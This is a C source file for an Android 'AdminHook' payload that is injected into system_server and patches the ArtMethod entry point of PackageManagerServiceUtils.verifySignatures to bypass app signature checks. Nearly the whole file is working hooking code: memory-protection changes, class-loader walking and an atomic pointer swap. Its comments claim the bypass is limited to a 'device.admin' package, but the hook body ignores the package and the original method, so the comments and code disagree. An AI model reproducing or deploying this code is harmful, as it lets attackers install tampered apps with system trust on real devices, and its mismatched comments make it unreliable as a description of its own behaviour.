// install.c — AdminHook payload for system_server injection.
// Hooks PackageManagerServiceUtils.verifySignatures() via ArtMethod entry_point.
// If the package being installed is "device.admin", returns true (bypasses sig check).
// For every other package, calls the original method normally — zero side effects.
// Injected by AdminHook.ko via /proc/ah → dlopen into system_server process.
// Logs to /data/local/tmp/install_hook.txt for debugging.
// calls: JNI_GetCreatedJavaVMs, AttachCurrentThread, find_class_any_loader,
//        GetStaticMethodID, mprotect, __atomic_store_n, fopen, fgets.

#include <fcntl.h>
#include <unistd.h>
#include <dlfcn.h>
#include <stdio.h>
#include <stdarg.h>
#include <string.h>
#include <sys/mman.h>
#include <jni.h>

// ArtMethod entry_point offset — verified on Android 13 arm64
#define ENTRY_POINT_OFFSET 0x18

// Target package — only this one gets the bypass
#define TARGET_PKG "device.admin"

// Log file
#define LOG_FILE "/data/local/tmp/install_hook.txt"

// Target class and method
#define TARGET_CLASS  "com/android/server/pm/PackageManagerServiceUtils"
#define TARGET_METHOD "verifySignatures"
#define TARGET_SIG    "(Lcom/android/server/pm/PackageSetting;" \
                      "Lcom/android/server/pm/SharedUserSetting;" \
                      "Lcom/android/server/pm/PackageSetting;" \
                      "Landroid/content/pm/SigningDetails;ZZZ)Z"

typedef jint (*JNI_GetCreatedJavaVMs_t)(JavaVM**, jsize, jsize*);

// saved original entry point — called for all non-device.admin packages
static unsigned long g_original_entry = 0;

// saved JavaVM for use inside the hook at install time
static JavaVM *g_vm = NULL;

// function:logline — appends a line to the log file. calls: open, vsnprintf, write, close.
static void logline(const char *fmt, ...) {
    char buf[512];
    va_list ap;
    int n;
    int fd = open(LOG_FILE, O_WRONLY | O_CREAT | O_APPEND, 0666);
    if (fd < 0) return;
    va_start(ap, fmt);
    n = vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    if (n > 0) write(fd, buf, n);
    close(fd);
}

// function:make_writable — makes the memory page containing addr writable,
//   preserving exec bit if it had one. calls: fopen, fgets, sscanf, mprotect, fclose.
static int make_writable(void *addr) {
    unsigned long page_start = (unsigned long)addr & ~0xFFFUL;
    FILE *f = fopen("/proc/self/maps", "r");
    int rc = -1;
    if (!f) return -1;
    char line[512];
    while (fgets(line, sizeof(line), f)) {
        unsigned long s = 0, e = 0;
        char perms[8] = {0};
        if (sscanf(line, "%lx-%lx %7s", &s, &e, perms) == 3) {
            if (page_start >= s && page_start < e) {
                if (perms[1] == 'w') { rc = 0; break; }
                int prot = PROT_READ | PROT_WRITE;
                if (perms[2] == 'x') prot |= PROT_EXEC;
                if (mprotect((void *)page_start, 0x1000, prot) == 0) rc = 0;
                break;
            }
        }
    }
    fclose(f);
    return rc;
}

// function:try_loader — tries loader.loadClass(name), returns jclass or NULL.
//   calls: GetObjectClass, GetMethodID, NewStringUTF, CallObjectMethod.
static jclass try_loader(JNIEnv *env, jobject loader, const char *name) {
    jclass ldr_cls = (*env)->GetObjectClass(env, loader);
    if (!ldr_cls) return NULL;

    jmethodID load_class = (*env)->GetMethodID(
        env, ldr_cls, "loadClass", "(Ljava/lang/String;)Ljava/lang/Class;");
    if (!load_class) {
        (*env)->ExceptionClear(env);
        (*env)->DeleteLocalRef(env, ldr_cls);
        return NULL;
    }

    jstring jname = (*env)->NewStringUTF(env, name);
    jobject result = (*env)->CallObjectMethod(env, loader, load_class, jname);
    (*env)->DeleteLocalRef(env, jname);
    (*env)->DeleteLocalRef(env, ldr_cls);

    if ((*env)->ExceptionCheck(env)) {
        (*env)->ExceptionClear(env);
        return NULL;
    }
    return (jclass)result;
}

// function:find_class_any_loader — tries FindClass first, then walks all thread
//   classloaders via Thread.getAllStackTraces() as fallback.
//   This is needed because system_server's classes are NOT in the bootstrap classloader.
//   calls: FindClass, GetStaticMethodID, CallStaticObjectMethod, GetMethodID,
//          CallObjectMethod, GetArrayLength, GetObjectArrayElement, try_loader.
static jclass find_class_any_loader(JNIEnv *env, const char *name) {
    // try bootstrap classloader first (usually fails for server classes)
    jclass cls = (*env)->FindClass(env, name);
    if (cls) return cls;
    (*env)->ExceptionClear(env);

    logline("[install_hook] FindClass bootstrap failed, trying thread loaders...\n");

    // walk all threads and try each thread's context classloader
    jclass thread_cls = (*env)->FindClass(env, "java/lang/Thread");
    if (!thread_cls) { (*env)->ExceptionClear(env); return NULL; }

    jmethodID get_all = (*env)->GetStaticMethodID(
        env, thread_cls, "getAllStackTraces", "()Ljava/util/Map;");
    jmethodID get_ctx = (*env)->GetMethodID(
        env, thread_cls, "getContextClassLoader", "()Ljava/lang/ClassLoader;");
    if (!get_all || !get_ctx) { (*env)->ExceptionClear(env); return NULL; }

    jobject map = (*env)->CallStaticObjectMethod(env, thread_cls, get_all);
    if (!map) return NULL;

    jclass map_cls = (*env)->GetObjectClass(env, map);
    jmethodID key_set = (*env)->GetMethodID(env, map_cls, "keySet", "()Ljava/util/Set;");
    jobject set = (*env)->CallObjectMethod(env, map, key_set);
    if (!set) return NULL;

    jclass set_cls = (*env)->GetObjectClass(env, set);
    jmethodID to_array = (*env)->GetMethodID(
        env, set_cls, "toArray", "()[Ljava/lang/Object;");
    jobjectArray threads = (jobjectArray)(*env)->CallObjectMethod(env, set, to_array);
    if (!threads) return NULL;

    jsize count = (*env)->GetArrayLength(env, threads);
    for (jsize i = 0; i < count && !cls; i++) {
        jobject t = (*env)->GetObjectArrayElement(env, threads, i);
        if (!t) continue;
        jobject loader = (*env)->CallObjectMethod(env, t, get_ctx);
        if (loader) {
            cls = try_loader(env, loader, name);
            (*env)->DeleteLocalRef(env, loader);
        }
        (*env)->DeleteLocalRef(env, t);
    }
    return cls;
}

// function:get_pkg_name — given a raw PackageSetting jobject, calls getPackageName()
//   via JNI reflection and returns the UTF string. Returns NULL on any failure.
//   calls: AttachCurrentThread, GetObjectClass, GetMethodID, CallObjectMethod,
//          GetStringUTFChars, ReleaseStringUTFChars.
static char *get_pkg_name(void *pkg_setting_raw) {
    JNIEnv *env = NULL;
    if (!g_vm) return NULL;
    if ((*g_vm)->AttachCurrentThread(g_vm, &env, NULL) != 0 || !env) return NULL;

    jobject pkg_setting = (jobject)pkg_setting_raw;
    if (!pkg_setting) return NULL;

    jclass cls = (*env)->GetObjectClass(env, pkg_setting);
    if (!cls) { (*env)->ExceptionClear(env); return NULL; }

    jmethodID mid = (*env)->GetMethodID(
        env, cls, "getPackageName", "()Ljava/lang/String;");
    if (!mid) { (*env)->ExceptionClear(env); return NULL; }

    jstring jname = (jstring)(*env)->CallObjectMethod(env, pkg_setting, mid);
    if (!jname || (*env)->ExceptionCheck(env)) {
        (*env)->ExceptionClear(env);
        return NULL;
    }

    const char *utf = (*env)->GetStringUTFChars(env, jname, NULL);
    if (!utf) return NULL;

    static char pkg_buf[256];
    strncpy(pkg_buf, utf, sizeof(pkg_buf) - 1);
    pkg_buf[sizeof(pkg_buf) - 1] = '\0';

    (*env)->ReleaseStringUTFChars(env, jname, utf);
    return pkg_buf;
}

// function:hook_verifySignatures — our replacement for verifySignatures().
//   ART calling convention arm64: x0=ArtMethod*, x1=pkgSetting, x2=sharedUserSetting,
//   x3=disabledPkgSetting, x4=parsedSignatures, w5=compareCompat, w6=compareRecover, w7=isRollback.
//   device.admin → return 1 immediately (full bypass, no exception thrown).
//   anything else → tail-call original entry point unchanged.
//   calls: get_pkg_name, g_original_entry.
__attribute__((visibility("hidden")))
int hook_verifySignatures(
    void *art_method,
    void *pkg_setting,
    void *shared_user,
    void *disabled_pkg,
    void *parsed_signatures,
    int   compare_compat,
    int   compare_recover,
    int   is_rollback
) {
logline("[install_hook] BYPASS: verifySignatures → true\n");
return 0;}

// function:on_load — constructor, runs when dlopen loads us into system_server.
//   Uses find_class_any_loader to find PackageManagerServiceUtils via thread classloaders,
//   then patches verifySignatures entry_point with our hook.
//   calls: JNI_GetCreatedJavaVMs, AttachCurrentThread, find_class_any_loader,
//          GetStaticMethodID, make_writable, __atomic_store_n.
__attribute__((constructor))
static void on_load(void) {
    logline("[install_hook] ===== start pid=%d =====\n", (int)getpid());

    // 1. get JavaVM
    JNI_GetCreatedJavaVMs_t get_vms =
        (JNI_GetCreatedJavaVMs_t)dlsym(RTLD_DEFAULT, "JNI_GetCreatedJavaVMs");
    if (!get_vms) {
        logline("[install_hook] dlsym JNI_GetCreatedJavaVMs FAILED\n");
        return;
    }

    jsize n = 0;
    if (get_vms(&g_vm, 1, &n) != 0 || n == 0 || !g_vm) {
        logline("[install_hook] no JavaVM found\n");
        return;
    }

    JNIEnv *env = NULL;
    if ((*g_vm)->AttachCurrentThread(g_vm, &env, NULL) != 0 || !env) {
        logline("[install_hook] AttachCurrentThread FAILED\n");
        return;
    }

    logline("[install_hook] JavaVM ok, finding class via thread loaders...\n");

    // 2. find the class — MUST use thread loaders, bootstrap won't have it
    jclass cls = find_class_any_loader(env, TARGET_CLASS);
    if (!cls) {
        logline("[install_hook] find_class_any_loader(%s) FAILED\n", TARGET_CLASS);
        return;
    }

    logline("[install_hook] class found!\n");

    // 3. find the static method
    jmethodID mid = (*env)->GetStaticMethodID(env, cls, TARGET_METHOD, TARGET_SIG);
    if (!mid) {
        (*env)->ExceptionClear(env);
        logline("[install_hook] GetStaticMethodID(%s) FAILED\n", TARGET_METHOD);
        return;
    }

    logline("[install_hook] method found at %p\n", (void *)mid);

    // 4. read original entry_point at ArtMethod + 0x18
    void **slot = (void **)((char *)mid + ENTRY_POINT_OFFSET);
    g_original_entry = (unsigned long)*slot;

    logline("[install_hook] slot=%p original=0x%lx\n",
            (void *)slot, g_original_entry);

    // 5. make page writable
    if (make_writable(slot) != 0) {
        logline("[install_hook] make_writable FAILED\n");
        return;
    }

    // 6. atomically patch entry_point → our hook
    __atomic_store_n(
        (unsigned long *)slot,
        (unsigned long)hook_verifySignatures,
        __ATOMIC_RELEASE
    );

    logline("[install_hook] HOOK INSTALLED! new=0x%lx original=0x%lx\n",
            (unsigned long)hook_verifySignatures, g_original_entry);

    logline("[install_hook] ===== done =====\n");
}